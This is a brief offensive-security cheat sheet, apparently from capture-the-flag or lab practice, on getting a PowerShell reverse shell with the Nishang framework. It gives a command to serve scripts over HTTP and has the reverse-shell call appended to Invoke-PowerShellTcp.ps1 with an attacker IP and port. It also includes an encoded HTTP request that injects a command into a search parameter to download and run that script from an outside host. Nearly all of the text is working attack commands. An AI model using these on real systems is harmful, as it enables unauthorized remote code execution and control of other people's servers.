## Goal
* For those servers with Powershell
* Link: https://github.com/samratashok/nishang
* git clone https://github.com/samratashok/nishang
* To open web server for download script: `python -m SimpleHTTPServer 80`

## Sample Usage
Invoke-PowerShellTcp
* cd nishang/Shells
* https://github.com/samratashok/nishang/blob/master/Shells/Invoke-PowerShellTcp.ps1
* Add at the end of `Invoke-PowerShellTcp.ps1`: `Invoke-PowerShellTcp -Reverse -IPAddress 192.168.254.226 -Port 5678`
* `GET /?search=%00{.exec|C%3a\Windows\SysNative\WindowsPowershell\v1.0\powershell.exe+IEX(New-Object+Net.Webclient).downloadString('http%3a//10.10.14.15/Invoke-PowerShellTcp.ps1').} HTTP/1.1`
* URL Encoding `: to %3a` and `a space to +`